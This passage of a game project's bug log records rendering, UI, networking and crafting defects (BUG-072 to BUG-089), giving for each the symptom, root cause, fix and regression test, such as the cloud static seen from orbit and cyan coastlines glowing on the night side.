had asymmetric coverage: its chat leg only exercised dialer-to-listener,
the exact direction that happened to work. Fixed: both directions now
register peers under the pinned public key (the dialer resolves it from
the trust row at connect time), and the test gained the reverse chat leg,
which reproduced the live drop red before the fix and is green after.
Live proof 2026-08-14: bot probes crossed BOTH ways between public.guide
and united-humanity.us, persisting as msg_type='federated_chat' with the
correct origin_server key on the receiving side.

## BUG-072: The HUD clock ran exactly lon/15 hours ahead of the sky (fixed v0.1164.0)

**Symptom:** at Silverdale (lon -122.7) the HUD read "20:04" while the sun
stood at 42 degrees due south - local NOON. The realism audit initially
read it as a ~3-hour ephemeris drift; the investigation found no drift at
all.

**Root cause:** the game clock is LON-0 mean solar time BY CONSTRUCTION
(dev_travel::planet_spin_from_time ties the planet spin to it, documented
there since v0.878), but every local-facing surface (the HUD clock, the
showcase "time" pin, and human reasoning about captures) treated it as
LOCAL time at the camera. The disagreement is exactly lon/15 = 8.18 h at
Silverdale. Smoking gun: every lit Silverdale vantage pinned time 20.2
(= local noon + 8.18) and the night vantage 8.2 (= midnight + 8.18) - the
authors had been hand-compensating without knowing it, and the warm-up
vantage at lon 13 (where the offset is ~50 min) never surfaced it.

**Fix:** one global clock stays authoritative (multiplayer needs
observer-independent planet orientation); the local-facing surfaces
convert: the HUD shows local solar time from the frame-lock anchor's
longitude (GuiGameTime.local_hour), and the camera request's "time" is
now the LOCAL hour at the vantage's lat/lon, converted in ipc.rs. The 7
hand-compensated vantage pins migrated to their true local values.

**Lock:** dev_travel::local_solar_time_puts_the_sun_at_the_astronomical_elevation
- the full chain vs the astronomical formula at 4 latitudes x 4 local
hours; the old behavior fails the Silverdale-noon cell by ~62 degrees.

**Deliberately unfixed here:** the model has no axial tilt (eternal
equinox; Season is decorative). Obliquity is its own future increment.

## BUG-073: The flown-camera starburst - a rig that teleports cannot see what a player who flies sees (fixed v0.1239.0)

**Symptom (operator, across v0.1235-v0.1237):** a cardinal-locked
starburst/balloon converging at the feet, visible from inside the cloud
layer and from space, clouds only, "cuts through clouds making them look
flat." Three successive fixes (epipole motion gate, motion floor,
unbiased supersampler) each dissolved a rig-visible artifact and left the
operator's untouched: "Doesn't appear like you actually affected the
thing at all."

**Why the rig was blind:** the rig TELEPORTS - camera.position stays
~30 m and the planet distance rides in the f64 ship_world_pos. The
operator FLIES, and with no floating-origin rebase the whole ~36,000 km
journey accumulates in the f32 camera.position (ulp 4 m). The two states
render differently, and every fix was verified on the wrong one.

**The repro:** ipc camera_request knob `far_frame_km` re-splits the same
absolute pose (camera.position takes the distance, ship_world_pos gives
it back; the frame lock preserves the split). Standing vantage
`starburst-far` = starburst-repro + far_frame_km 36000. Red first try:
murky whole-frame veil + cardinal speckle cross at the nadir.

**Root causes (three, in dominance order):**
1. `dist = render_off.length()` in the celestial draw loop - planet
   distance measured from the SHIP-FRAME ORIGIN, not the camera.
   [CloudRegime] read px=280 mix=0.00 at 4.3 km: the ORBITAL far-map
   cloud regime + starved planet LOD rendered from inside the cloud
   layer. Fixed: camera-relative in f64.
2. The cloud motion delta computed in f32 at planet magnitudes -
   centimeter true motion snapped to an axis-aligned lattice, feeding
   map reprojection, resolve prev_dpos, and the motion gates (a parked
   camera read phantom motion, so temporal history never converged).
   Fixed: f64 end to end, only the final small delta cast down.
3. cloud_resolve.wgsl reprojected via (cam + rd*t) - (cam + dpos),
   rounding two small quantities through the huge camera position.
   Fixed: small form normalize(rd*t_w - prev_dpos).

**Lesson (the general rule):** verify on the STATE THE PLAYER ACTUALLY
REACHES, not the state the rig constructs. Any dev shortcut that places
the camera differently from how a player arrives there (teleport vs
flight, fresh boot vs long session) can hide an entire defect class.
starburst-far is the standing regression; the architectural cure for
the class is a floating-origin rebase (PRIORITIES follow-up).

## BUG-074: The nadir rosette was the cloud family read ninety degrees around the planet (fixed v0.1282.0)

**Symptom (operator, v0.1232.5 through v0.1281.1, reported in nearly every
session for a week):** looking straight down from inside or just above the
cloud layer, a starburst of radial slivers, wedges and bright lines
converging exactly at the feet, fading toward the horizon. Present at
Medium, High and Ultra, absent at Low, and untouched by every F10 toggle:
temporal, dither, shape frame, uniform step, sample-anchored march, the
world-anchored shape, height-varying walls, the thin deck, the wide edge,
every density-component bisect, the in-cloud light, the field warp.

**Cause:** `cloud_march_core` picks ONE cloud regime (family: band base and
top, cover bias, extinction, tint) per ray from the type field at the
midpoint of the ray's segment. The v0.1232.5 horizon-seam fix changed that
midpoint from the CLIPPED segment to the UNCLIPPED top-shell chord so the
family could not flip across the base-shell tangent. For a camera inside
or above the slab looking down, that chord runs through the planet and its
midpoint sits about ninety degrees around the globe, in the pixel's own
screen azimuth. Screen azimuth therefore mapped to far-hemisphere azimuth
and screen radius to angular distance: the 8-19 degree type-noise cells
printed as wedges radiating from the nadir, sectors whose band base lay
above the camera rendered as see-through slivers of ocean, and the pattern
was correct only toward the horizon where the lookup became local again.
Low has no regime, which is why it alone was clean.

**Why fifteen increments missed it:** the CPU twin pins the type, so it
could not see a per-ray lookup; the synthetic checker replaced the density
AFTER the regime gate, so it proved the projection right and was read as
proving the artifact unavoidable; and every A/B toggled a march, dither,
shape or lighting term while the regime line sat outside all of them.

**Fix:** the lookup point is the segment midpoint but never farther than four
slab thicknesses down the ray (`reg_reach`). Down-looks are local; at the
base-shell tangent both neighbouring rays are far longer than the cap, so
the v0.1233 continuity holds (worst jump under the cap, about 0.1 degree
on the sphere, far inside one type cell).

**Proof:** operator-bm12 (lat -11.09, lon -153.95, 1.63 km, straight down,
clock pinned, in-cloud light on), same build, one line changed: inner-bin
radial coherence +0.91 / +0.81 / +0.96 to 0.00 / 0.00 / 0.00, slivers 2 to
0, grain 1.03 to 0.23; the frame turned from the starburst into plain fog,
the honest view from inside the local deck. Found by a fresh read-only panel
(five lenses, two refuters per candidate) whose march-lens reader reproduced
the predicted far-hemisphere pattern offline against the on-disk capture (r
0.66) before anything was rebuilt.

## BUG-075: Clicking a section title did nothing, only its triangle toggled (fixed v0.1314.0)

**Symptom:** on every page that uses `widgets::section_disclosure` (the
inventory's Status and Equipment sections among seven callers), a click on
the section's TITLE text showed the text-selection cursor and left the
section as it was; only the small triangle toggled it. The runtime verifier
saw it on the inventory wall on 2026-09-16 (a `Text` cursor over "Status",
no change), and the first live run of `just verify-screens` hit it when it
tried to collapse Status to bring the Home container into view.

**Cause:** the widget made the whole header row clickable but drew the title
with `ui.label`, and egui labels are selectable by default; a selectable
label takes the press for a text-selection drag, so the row's click never
fired when the press landed on the text. The same defect had just been fixed
on the inventory's container header labels (rung 6 of the screens ladder),
which is how the pattern was recognised.

**Fix:** the title is `egui::Label::new(..).selectable(false)`: a section
title is a control, not prose. Pinned by
`gui::screen_surface::tests::a_section_title_click_collapses_it_and_brings_home_into_view_on_a_wall`,
which clicks the Status title on a wall-sized inventory through the same
event API the look ray uses and asserts the section's Weight card is gone;
with the fix reverted it fails (proven 2026-09-18).

**Lesson:** any egui label that sits inside a click target must be
non-selectable, or the click target is only the part of the row that is not
text. Check for this whenever a "row is clickable" claim is made.

## BUG-076: The F10 sidebar rendered under the HUD and took no input (fixed 2026-09-18)

**Symptom:** the operator, 2026-09-18: "the F10 menu that allows me to
adjust clouds and other stuff pops up but, I can't interact with any of the
stuff inside it." The sidebar drew, the cursor was free, nothing on it
responded to a click. It had been this way since the panel became a LEFT
SIDEBAR on 2026-09-05 (U1); the Window it replaced had worked.

**Cause:** the in-game HUD (`hud::draw`) is a non-interactable egui `Area`
in the Middle order that began with `ui.allocate_rect(screen,
Sense::hover())`, a full-screen widget rect "so the layer has a size".
egui's hit test (`hit_test.rs`, the `included_layers` walk) does not consult
an Area's `interactable` flag and does not care that a rect only senses
hover: it walks widget rects top-down and STOPS at the first one that covers
the search area, so every widget in a Background-order layer underneath is
dropped. A `SidePanel` lives in the Background order. The old F10 `Window`
was a Middle-order Area created AFTER the HUD, so it sat above it; the
sidebar sat below it and could never be clicked. The construction editor's
side panels had hit the same wall in v0.461, which is why lib.rs skips the
HUD in build mode; the sidebar was the first Background panel drawn
alongside the HUD since. `wants_pointer_input()` still read true over the
sidebar (the HUD is skipped by `layer_id_at`, so the panel counted as an
area), which is why the click did not reach the game either: it went
nowhere.

Candidates ruled out on the way: `reconcile_cursor` runs every redraw and
its predicate includes the expanded sidebar (the cursor WAS free);
`egui_consumed` only gates the game's handling, never egui's; the screens'
`route_button` runs only when `!egui_consumed`, so it never saw the click;
the crosshair is a `layer_painter` with no widget rect; the panel is drawn
by exactly one code path (`lib.rs`, the main egui closure); winit passes
F10's WM_SYSKEYUP to `DefWindowProc` only when the window has a native
menu, so Windows menu mode is never entered.

**Fix:** the HUD allocates no rect at all; every element paints at absolute
screen coordinates through the painter, whose clip rect is the whole screen
regardless of the Area's (now empty) size, so nothing visible changed.
Pinned by `cloud_dev::tests::a_sidebar_checkbox_click_flips_its_flag_under_the_hud`,
which draws the HUD and the sidebar in one headless frame, locates a
checkbox by its drawn text and clicks it with the canonical move / press /
release; with the allocation restored it fails (`before == after`, proven
2026-09-18). Its twin `..._when_the_panel_is_alone` passes either way, which
is what localised the fault to the shared frame rather than the panel.

**Lesson:** a full-screen widget rect in a higher egui order is opaque to
every panel below it, even with `Sense::hover` and even in an Area marked
non-interactable. A paint-only overlay must allocate nothing: use the
painter (or a `layer_painter`) and no `allocate_rect`. When a panel "shows
but won't click", list every Area drawn in the same frame and check their
rects before reading the input path.

## BUG-077: `vsync: false` killed the app on its first frame (fixed v0.1315.0)

**Symptom:** with `"vsync": false` in config.json the app died on its FIRST
rendered frame, menu or world (`wgpu_hal::dx12 ResizeBuffers failed ...
0x887A0001`, `surface configuration failed: window is in use`, then
`PANIC ... In Surface::configure / Invalid surface`). Toggling VSync off in
Settings at runtime would hit the same panic and, because the setting is
persisted, every later launch would die the same way. Found by the
2026-09-18 frame-cost measurement, reproduced twice by the runtime verifier
(once without ever entering the world, which is what placed it on the first
frame rather than at world entry).

**Cause:** the settings-apply block runs at the TAIL of the frame arm in
`src/lib.rs`, where that frame's swapchain `TextureView` is still in scope,
and `Renderer::set_vsync` reconfigured the surface right there. DXGI refuses
`ResizeBuffers` while a back buffer is still referenced (wgpu-core's own
comment at the acquired-texture check names this hole, gfx-rs/wgpu#4105),
and wgpu's default fatal error handler ends the process. `vsync: true` never
showed it because the surface already sat in AutoVsync and the old code only
reconfigured on a change.

**Fix:** `set_vsync` records the wanted present mode
(`Renderer::pending_present_mode`) and `apply_pending_surface_config` applies
it at the start of the next frame, before the surface texture is acquired,
when no view of it can be alive. Pinned by
`renderer::vsync_deferral_tests` (the mapping and the change-only rule);
the runtime proof is a rig boot with `vsync: false` in the rig's config that
reaches the world with zero panics.

**Lesson:** never reconfigure the surface from inside the frame arm. Window
resize already runs from `WindowEvent::Resized`, outside it, which is why
resizing never crashed.

## BUG-078: pressing Play threw the player onto the Profile page instead of into the world (fixed v0.1323.0)

**Symptom:** the operator, 2026-09-19: "I tried to log into the game but
instead of loading the game world it threw me into the profile page. I can't
seem to get into game." Play was unusable for the whole life of v0.1322.0 and
v0.1322.1. Reproduced exactly with the dev IPC: boot, click Play at (42, 18),
read back `active_page`. v0.1321.1 returns `None` with `world_loaded: true`
(in the world); v0.1322.1 returns `Real` (the page titled Profile).

**Cause:** v0.1322.0's home redesign put a standing mirror in the bedroom, and
that mirror is a screen. It declares `source: "profile"`, which is exactly the
pattern the home is arranged by: the page shown where a person would go to use
it. In-world wall screens draw real pages through
`gui::dispatch::draw_tool_page`, the same dispatch the main UI uses, against
the same `GuiState` (the screen surface swaps the texture handles, not the
navigation state). And `pages::profile::draw` opened by writing
`state.active_page = GuiPage::Real`, which was its way of aliasing the Profile
page id onto the canonical editor.

So Play loaded the world, the world drew the mirror among the nearest screens
in range, the mirror set the app's page, and the player was back out of the
world before seeing a frame of it. The world stayed loaded and ticking behind
the page, which is why the run log of a failed attempt is indistinguishable
from a normal session: NPCs moving, position updates, a clean save on exit.

**Fix:** a page draw may not steer the app. `profile::draw` now only draws.
The alias is resolved once, in the main UI's own egui frame in `src/lib.rs`,
immediately before the nav bar, where which page the app is on is that code's
business and nothing rendering on a wall can reach it.

**Gate:** `no_page_drawn_on_a_wall_screen_changes_the_app_page`
(`src/gui/screen_surface.rs`) loads `data/machines/home.ron`, takes every
screen the catalog and its instances declare, and for each one that resolves
to a page draws it on a `ScreenCore` and asserts `active_page` is untouched.
It walks the shipped home rather than a hand-kept list, so a screen added
later is covered without anyone remembering the test exists, and it refuses to
pass quietly if the home stops declaring page screens or if the mirror is not
among the ones it checked. Proven red by restoring the old line: it fails
naming `standing_mirror`.

**Lesson:** the moment a rendering surface can show a real page, every page
draw becomes a shared function with two callers, and anything it writes to
global state is written on behalf of both. Nothing static could see this:
the page rendered correctly, the world loaded correctly, the only symptom was
that the game would not start. What found it was driving the real build and
reading one value back.

## BUG-080: the cloud deck changes coverage AND position as you change altitude (FIXED v0.1330.0)

**Symptom:** the operator, descending toward Earth: "As I descend the clouds
become 100% thick. From high orbit they look okay but, as I get closer to the
cloud layer it fills in slowly ... it is very immersion breaking for it to morph
instead of remaining consistent in its positioning." Four screenshots at 2770,
88.7, 71.4 and 47.9 km show steadily growing cover.

**Reproduced on a fixture.** `stormfade-*` holds one column with a storm pinned
and coverage deliberately unpinned, so only camera altitude varies. Mean
luminance in the centre crop: 72.3 at 200 km, 63.3 at 120, 62.3 at 90, 61.5 at
60, then **203.2 at 30 km** and 200.8 at 10 km. At 60 km the HUD reads Storm over
an empty ocean; at 30 km the frame is an edge-to-edge cloud carpet matching his
own 47.9 km shot. A 3.3x change from flying lower.

**Cause:** `src/engine/frame_shells.rs` derives two numbers from the weather
condition (Storm = 0.95 coverage floor, 0.95 placement bypass) and then fades
BOTH by camera altitude: `wx_fade = (1 - (h_km - 30) / 90).clamp(0, 1)`. The
bypass is `params2.w`, which the shader reads as the fraction of the live MODIS
placement to abandon in favour of the procedural field. So descending does two
things at once: coverage climbs toward the storm floor, and the cloud LAYOUT
cross-fades between two unrelated spatial patterns. The second one is the
"morphing" he reported.

**Root cause:** `crates/humanity-systems/src/weather.rs` carries ONE condition for the whole
body, with no latitude, longitude or extent. A global fact applied to a visible
hemisphere paints the hemisphere, so the only lever available was to turn it
down as the visible area grows. The ramp was itself the fix for an earlier
report by the same person (v0.1183: "from high orbit the operator watched a
local Storm paint the ENTIRE planet 95% white"). It traded a planet-wide
artifact for a descent artifact; both are the missing spatial dimension.

**NOT the renderer.** The `covladder-*` fixtures pin coverage and type, which
bypasses the weather path, and they stay flat from 20,000 km down to 20 km. The
defect is in how weather reaches the deck, not in how the deck is drawn.

**Not this bug:** the HUD temperature falling from 20C to -8C during the descent
is `temperature_at_player` carrying a real altitude lapse, working as designed.
The condition changing Clear to Storm was the global sim rolling over during the
minutes of flight, not an altitude effect.

**Fix designed, not built:** `docs/design/weather-spatial-extent.md`. Give a
weather system a position and a radius, weight it by distance from the SAMPLE's
ground point instead of camera altitude, and delete `wx_fade`. Blocked on one
new per-frame scalar with no free channel to carry it; the doc records which
pads are actually taken (swizzles hide most of them) and why the uniform
extension needs its own commit with a world-entry boot.

**FIXED v0.1330.0.** Weather stopped being a global scalar faded by camera
altitude and became an environment REGION with a position and a radius
(`docs/design/environment-fields.md`). `wx_fade` is deleted; nothing in the
cloud path reads camera altitude any more. The shader resolves the region once
per ray at the point where the ray ENTERS the cloud slab and uses it for both
the coverage floor and the placement weight.

Measured on `stormfade-*`, one column, storm pinned, only altitude varying:

| altitude | before | after |
| --- | --- | --- |
| 200 km | 72.3 | 200.6 |
| 120 km | 63.3 | 201.9 |
| 90 km | 62.3 | 202.5 |
| 60 km | 61.5 | 202.5 |
| 30 km | 203.2 | 202.7 |
| 10 km | 200.8 | 201.0 |

A 1 percent spread across the whole descent, against a 3.3x cliff before. The
orbital guard holds too: 12,000 km is unchanged at 22.1 and 2,000 km moves
106.1 to 107.8, so a local storm does NOT whiten the marble and the v0.1183
artifact the altitude ramp existed to prevent has not come back.

**Two bugs were found on the way and are worth keeping:**

1. The anchor is sticky by design, so the rig pinned the weather and THEN flew
   to the vantage, leaving the storm at the spawn point. A dev teleport now
   re-places the weather, because a teleport is not travel.
2. The ray's ground point must be the slab ENTRY, not its closest approach to
   the body centre. For a nadir ray the closest approach IS the centre, so the
   normalize was of a zero vector. Every nadir fixture read exactly zero
   influence while the CPU instrument reported 1.0, and it was that
   CONTRADICTION that localised it. The 1 Hz `[EnvRegions]` line in
   `frame_shells.rs` exists for exactly this and stays.

## BUG-079: clouds from orbit rendered as black-and-white static at every quality (PARTIALLY fixed v0.1326.0, REOPENED 2026-09-20)

**Symptom:** the operator, flying above the Earth: "the clouds look weird in
that they're awfully dark and white in spots to the point of looking like old
TV static ... Up close the clouds look better but, far away they look weirdly
dark." He then produced the A/B that settled it: five screenshots from one
camera at 752 km, cloud quality off / low / medium / high / ultra. Off is
clean. Low is blurry with straight tile-boundary lines. Medium, high and ultra
are per-pixel black/white/grey noise. **Ultra looked and performed the worst of
the five**, at 10 fps.

**Cause:** a cloud edge in this renderer is two hard things - a carve hinge
0.005 noise units wide on the noise body (`cloud_carve` in `40-clouds.wgsl`)
and a 90 m rind on the constructed body (`cv2_density_tail` in
`41-cloud-bodies.wgsl`). One pixel at 873 km covers about 700 m, so both sit
far below a single sample. A pixel landing on an edge is therefore a coin flip,
and from orbit nearly every pixel lands on an edge. The mean is right and every
individual pixel is binary, which is what static IS.

That also explains the quality ladder being INVERTED: Ultra does not march more
finely, it asks for finer clouds at the same sampling rate, and detail below
the sampling limit can only alias - while costing more to produce.

**Fix:** both edges widen with the sample footprint
(`cloud_edge_foot_ramp`): 1x below a ~170 m footprint, 3x above ~700 m, so a
sample standing for a mixture of cloud and gap returns the mixture. The
constructed body's skirt is on by default. Both were already in the tree as dev
experiment bit 6; the experiment was right about what to do and wrong about
scale, applying full width at every distance, which is why it never became the
default.

**Three things the A/B ladder settled** (fixtures committed in
`tests/visual/vantages.json`, all runnable with
`node scripts/probe-sweep.js --only <id> --operator-config`):

- `orbit-873-carve-x3` / `-x6` / `-x10`: three times is enough. The three are
  indistinguishable and x20 flattens the deck into a sheet.
- `orbit-873-carve-only` / `orbit-873-skirt-only`: **both edges must move
  together.** Widening either alone leaves the static exactly where it was,
  because the orbital deck mixes both body models and whichever one stays hard
  keeps flipping.
- The ramp must read the UNCLAMPED footprint (`lodb`), not a mip level.
  `cloud_lod` clamps at 0 and BOTH ends of the range land there: 12 km altitude
  gives a 25 m footprint and 873 km gives 726 m, and both read as lod 0 after
  the clamp. The first attempt gated on the mip and did nothing at all.

**Verified** at the operator's own settings, panics 0: 873 km ultra clean,
2000 km much improved (speckle remains near the limb and on some coasts - still
open), 12 km unharmed, forest ground unharmed.

**Known and documented in the shader:** the skirt is NOT footprint-ramped.
Publishing the ramp from `cloud_v2_body` did not survive to the density tail -
the static came straight back with it in place, while the same build with the
skirt unconditional was clean - and the per-ray body cache is the likeliest
reason. It does not need the ramp today (the near-field guard is
indistinguishable either way) but that is the first thing to try if a close-up
vantage ever disagrees.

**Lesson, and it cost hours:** when a change that should be arithmetically
identical to a working experiment does nothing, stop reasoning and force the
whole effect on with NO conditions to confirm the look first. That proved the
model in one build. Then add one condition at a time, capturing between each,
and the broken one names itself. Every wrong turn came from deriving a
footprint instead of measuring one, and from changing two things per build.


**REOPENED 2026-09-20, and the cause above is only half of it.** The edge
widening did its job on the coverage channel: at 2000 km the marched alpha now
comes back clean. The static did not go with it. Captured at the operator's own
graphics settings, `approach-2000km-high` (High is the DEFAULT tier, so this is
what every user sees) shows cloud masses with correct, coherent silhouettes
whose interiors are per-pixel black-and-white noise.

Bisected with the screen-path channel instrument in
`assets/shaders/pbr/45-cloud-temporal.wgsl`, which renders one raw ingredient of
the march as greyscale THROUGH the same resolve and composite as content:

| channel | vantage | result |
| --- | --- | --- |
| 1, coverage alpha | `orbit-2000-high-mask` | clean, coherent, crisp edges |
| 3, ambient luminance | `orbit-2000-high-amb` | clean, flat even grey |
| 2, direct-sun luminance | `orbit-2000-high-sun` | GRAINY, the carrier |

Also refuted, each built and captured: the sun-shadow CACHE
(`orbit-2000-high-nolight`, `cloud_light 0`, indistinguishable from baseline)
and the per-pixel march DITHER (`orbit-2000-high-nodither`, `cloud_dither 0`,
indistinguishable). What remains inside channel 2, per its own doc: sun taps,
powder, cavity-on-direct.

Note for whoever picks this up: the quality-ladder inversion explained above is
still true and still unfixed at Ultra, but it is a SEPARATE defect from the
static on the default tier. Fixing Ultra's coverage collapse would not have
touched what the operator reported.

## BUG-081: coastlines glowed cyan on the night side of the planet (FIXED v0.1331.20)

**Symptom:** from orbit, with the sun nowhere in frame, every shallow shelf on
the dark half of the Earth was traced in pale cyan: the Bahamas bank, the
Yucatan shelf, the Gulf coast. Deep ocean and land were correctly black. The
operator reported it across several releases, and the report that finally made
it reproducible was "I'm still able to see it even when on the dark side of the
Earth without the sun visible."

**Why it survived four earlier fixes.** Each was a real defect of the same
shape, a light term with no local sun gate, and each was fixed correctly:

| earlier fix | what it gated | why it did not end the glow |
| --- | --- | --- |
| water sky mirror (`w_lut_day`, 20-surface-detail) | the camera-centric sky LUT reflected by water | the water shell is transparent over the shelf |
| BUG-057 #3 (`underwater_apply`) | the water-column in-scatter, by `sun_direction.w` | that value is a GLOBAL, and the celestial pass stamps it at 2.5 |
| ambient floor (`under_sky`, 80-fragment-shared) | the silhouette floor on planets | the floor was not what lit it |
| fill gate (v0.1186) | the fixed cool fill light on type 12 | nor was the fill |

The second row is the one. It looked fixed, and the comment beside it said
"no sun, no glow", but the number it multiplied by is one value for the whole
frame. The celestial pass that draws planet terrain writes it as a hardcoded
2.5 (the TERRAIN TERMINATOR GATE note in `80-fragment-shared.wgsl` records
this), so the night half of the planet read as full daylight.

**Cause:** `underwater_apply` adds a navy in-scatter
`(0.008, 0.030, 0.055) * sun_day` to every seabed fragment below sea level,
weighted by the water column's opacity. With `sun_day` stuck at 1.0 it lit the
seabed at midnight. It traced coastlines because the opaque ocean shell hides
the seabed over deep water and fades out over the shallow shelf, which is
exactly where the seabed shows through.

**How it was found**, since four rounds of reasoning had not: a fixture that
reproduces it (`coast-night-2000`, local midnight over the Bahamas bank,
clouds off) and elimination, scoring blue-dominant pixels inside the planet
disc (5.066 percent baseline). Unchanged by the ocean shell painted black in
both branches, `sky_ambient` zeroed, the ambient floor removed, the fill light
zeroed, the water emissive zeroed, and terrain albedo plus emissive zeroed
together. Gone (0.004 percent, disc mean 2.717 to 0.190) with the in-scatter
alone zeroed, which matched painting the entire terrain entry black.

Two traps worth keeping. First, a magenta positive control could not have
failed: magenta saturates red and blue, so a `blue > red` classifier can never
count a cyan overlay drawn on top of it. Painting BLACK is the non-saturating
version and is the one that proved ownership. Second, the first whole-frame
metric was dominated by the Milky Way at the frame edge; restricting to a disc
fitted from the terrain itself is what made every later number mean something.

**Fix:** the in-scatter is gated by the fragment's own sun elevation, taken
from the sea sphere the function already reads, through the same
`TERRAIN_TERMINATOR_LO/HI` band that lights the seabed beneath it, so the
column and the seabed go dark together. No call site changed.

**Verified** before and after at identical settings (66 of 66 match):

| vantage | before | after | pixels changed |
| --- | --- | --- | --- |
| `coast-night-2000`, midnight | L 3.84, 5.589% blue | L 0.88, 0.011% | 13% |
| `coast-noon-2000`, same camera at noon | L 73.73 | L 73.73 | 0.014% |
| `shore-limb-0630`, terminator in frame | L 13.61 | L 13.58 | 0.6%, all night-side |

A change map of the dawn frame shows the changed pixels confined to the dark
side, with no seam along the terminator.

**Do not re-flag:** a black night side with no cyan is correct. The Earth has
no light of its own on a moonless night apart from city lights and airglow,
neither of which the renderer draws yet.

## BUG-082: nothing in the build menu could ever be built (FIXED v0.1339.0)

**Symptom:** every blueprint in `data/blueprints/basic.ron` (foundations,
walls, door, window, roof, crafting table, furnace, chest, bed) was refused
in play with "need 6x wood to build Wood Wall" and the like, however much
lumber, stone or iron the player carried.

**Cause:** the catalog named its materials `wood`, `stone`, `iron`,
`silicate` and `fiber`. None of those is an item id; the items are
`wood_plank_0`, `stone_brick_0`, `iron_ingot_0`, `glass_pane_0` and
`fiber_bundle_0`. Since v0.746 the ConstructionSystem consumes real
materials by item id, so a count of "wood" was always zero.

**Why the tests did not see it:** the build tests stock the player with the
blueprint's OWN material ids before building, so a fake id passed through
them untouched. The evidence was the setup, not the game.

**Fix:** the 15 material references mapped to the real items, each craftable
from an existing recipe (planks from logs, bricks from clay or cut stone,
ingots from ore, glass from sand, fiber from plants).
`every_blueprint_material_is_a_real_item` reads the shipped `items.csv`
and fails on any blueprint material that is not an item; it was run red on
the old catalog first (15 missing references, every blueprint).

**Found by:** reading what `Structure.provides` feeds while persisting
builds for offline progression (2026-09-25).

## BUG-083: tanning turned one hide into two hides, forever (FIXED v0.1351.0)

**Symptom:** `tan_leather` took one `leather_hide_0` and salt and gave two
`leather_hide_0`, the same item, so every tanning doubled the hides.

**Cause:** there was no separate item for tanned leather in the recipe; the
output reused the input id.

**Fix:** tanning now turns one raw hide into one `leather_0` (tanned
leather, 35% of the raw hide's mass per UNIDO's leather mass balance), and
16 leatherwork recipes take `leather_0`. `tests/byproduct_use_lint.rs`
fails any recipe that hands back more of an input than it takes (four older
multipliers are allowlisted with reasons; the list may only shrink).

**Found by:** the byproducts rung's mass-balance review (2026-09-26).

## BUG-084: a worn tool came back new after being stored (FIXED v0.1351.0)

**Symptom:** putting a worn hammer into home storage and taking it back gave
a fresh one: tool wear (v0.1348.0) did not survive the backpack/storage
transfer.

**Cause:** the transfer carried only an item id and a quantity, and the
storage pool's `PlacedItem` had no wear field.

**Fix:** the transfer is a `TransferOp` carrying wear and grade both ways,
`PlacedItem` stores them, `Inventory::add_item_worn` / `remove_worn` keep
the picked stack's wear, and storage entries only merge when wear and grade
match. `a_worn_tool_keeps_its_wear_through_storage` was run red both ways.

**Found by:** reviewing the tool-wear rung the same day it shipped.

## BUG-085: 13 crafting stations could be crafted but never placed (FIXED v0.1357.0)

**Symptom:** in the one-person home about 160 recipes could not be made: the
forge, anvil, stove, oven, electronics bench, sewing machine, loom,
chemistry set, composter, sawmill, grain mill, fuel refinery and water
purifier never existed, although `build_*` recipes crafted each one.

**Cause:** the `build_*` recipes produced station ITEMS that nothing could set
down; the station gate counts placed home machines and built structures.

**Fix:** a blueprint per station that consumes the crafted item
(`data/blueprints/basic.ron`); `recipe_sources_lint`
`every_recipe_station_can_be_built` fails on a station no blueprint builds
(red on the old catalog, naming all 13). Built electric stations draw home
power since v0.1358.0.

**Found by:** the gameplay gap survey (2026-09-25).

## BUG-086: the water pump offered "Drink" (FIXED v0.1354.0)

**Symptom:** the inventory's Drink button appeared on the water pump, the
water purifier, the water tester, empty bottles and shampoo.

**Cause:** the button guessed from the item id prefix `water_` and from the
subcategory "liquid" instead of the food data.

**Fix:** the buttons ask `food::consume_kinds`, built from the same
`item_profiles.ron` and `food_system.ron` the food system uses.
`consume_kinds_says_what_is_drunk_what_is_eaten_and_what_is_neither` was
run red first.

## BUG-087: NPC shops sold 16 items that do not exist (FIXED v0.1354.0)

**Symptom:** `data/npcs.ron` shop lists named `seed_bag_0`, `torch_0`,
`poultice_0`, `ale_0`, `engine_gasoline_0` and others with no items.csv row.

**Cause:** shop lists were written before or apart from the item catalog, and
nothing checked them.

**Fix:** mapped to the real items (or removed where none exists; the glass
flask became a real item); `recipe_sources_lint` `npc_shops_sell_real_items`
fails on any shop item that is not in items.csv (it failed on the real data
first). `data/tech_tree.ron` is left out on purpose: the game does not read
it yet and it names future items by design.

## BUG-088: eight defects in the day's crafting and storage work, found by review (FIXED v0.1360.0)

An independent review of v0.1345.0..v0.1359.0 (a read-only critic agent that
reproduced seven of them against the crate) found:

1. **Saving wiped the wear and grade of everything carried.** The save kept
   only (id, count). Now `WorldSave.inventory_state` keeps each stack's
   (wear, grade) in order and the restore puts each stack back as it was.
   Test `carried_tools_keep_their_wear_and_grade_across_a_save`.
2. **Power shedding flip-flopped every tick,** so a craft could start without
   power and the "paused" notice repeated. `ElectricalSystem` counted a load
   shed last tick as 0 W, so it fit and switched back on. It now counts every
   load's draw, and a station with a craft on it keeps its working demand
   while shed. Tests `a_shed_load_stays_shed`,
   `a_stove_short_of_power_pauses_once_and_stays_paused` (both systems ticking).
3. **The vendor bought defective goods for 0 CR and sold whichever grade was
   last.** `vendor_sell` now sells one named grade at its price, refuses
   defective goods, and the Sell tab lists each stack with its grade and price.
4. **Filling a jerrycan was refused with room in the pack:** the empty's
   volume was counted twice. Filling is now a swap.
5. **Storing a tool in a machine vessel (the Tool Rack) renewed it:** a
   vessel keeps a count, not each tool's wear and grade. Durable goods are no
   longer offered to vessels, and machine outputs skip vessels for them.
6. **Putting away one grade could take another** when the grade spanned
   several stacks. `remove_worn` takes every matching stack first.
7. **A pack with every slot full lost the empty bottle after a drink.** A slot
   is made for it.
8. **A restored automated batch ignored its machine's power,** holding the
   stand-in entity it was restored with. Held and busy checks find the machine
   by id. Test `a_restored_batch_holds_on_its_own_machines_power`.

Each test was run red by undoing its fix first.

## BUG-089: crops sown from the Garden panel's bed Plant button were never drawn (FIXED v0.1364.0)

The bed/tray/field Plant button tagged each crop's `tower_id` with the machine
TYPE ("staple_grain_tray") and numbered the units 0..count. The plant renderer
(`src/engine/home_meshes.rs`) places crops by tower design id or machine
INSTANCE id, found neither, and skipped them, so the crops grew, were
harvestable in the panel, and were invisible in the world. The showcase
auto-seed tagged instances, which is why the showcase garden always showed.
Found while making grow lights reach only nearby machines, which needs the
same thing the renderer does: where each crop stands. Fix: the farming system
expands a TYPE into its machines ("grow_instances", published by the engine)
and sows one crop per plot of each, tagged with the machine. Test
`planting_a_bed_type_sows_every_plot_of_every_machine`, red with the
expansion switched off.

